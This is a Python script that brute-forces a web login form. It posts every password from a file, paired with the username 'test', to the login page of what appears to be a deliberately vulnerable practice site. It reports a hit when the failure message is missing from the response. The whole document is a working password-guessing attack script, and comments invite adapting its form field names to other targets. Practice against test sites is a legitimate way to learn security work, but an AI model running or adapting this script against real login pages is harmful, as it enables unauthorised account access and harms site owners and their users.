import requests

# Variables
login_url = "http://testphp.vulnweb.com/userinfo.php"
username = "test"
password_file = "passwords.txt"

# Start a session to maintain cookies
session = requests.Session()

# Read passwords from file
try:
    with open(password_file, "r") as file:
        passwords = file.read().splitlines()
except FileNotFoundError:
    print(f"Password file '{password_file}' not found!")
    exit(1)

print(f"Target: {login_url}")
print(f"Attempting brute force with username: {username}")

for password in passwords:
    # Prepare login data
    login_data = {
        "uname": username,    # Field name for username (update as needed)
        "pass": password,     # Field name for password (update as needed)
        "login": "Login",     # Submit button name (update as needed)
    }

    # Send the login request
    try:
        result = session.post(login_url, data=login_data, timeout=10)
        result.raise_for_status()
    except requests.RequestException as e:
        print(f"Error during login attempt: {e}")
        continue

    # Check the response for success or failure
    if "Invalid username or password" not in result.text:  # Update based on actual failure text
        print(f"Success! Username: {username}, Password: {password}")
        break
    else:
        print(f"Failed attempt with password: {password}")
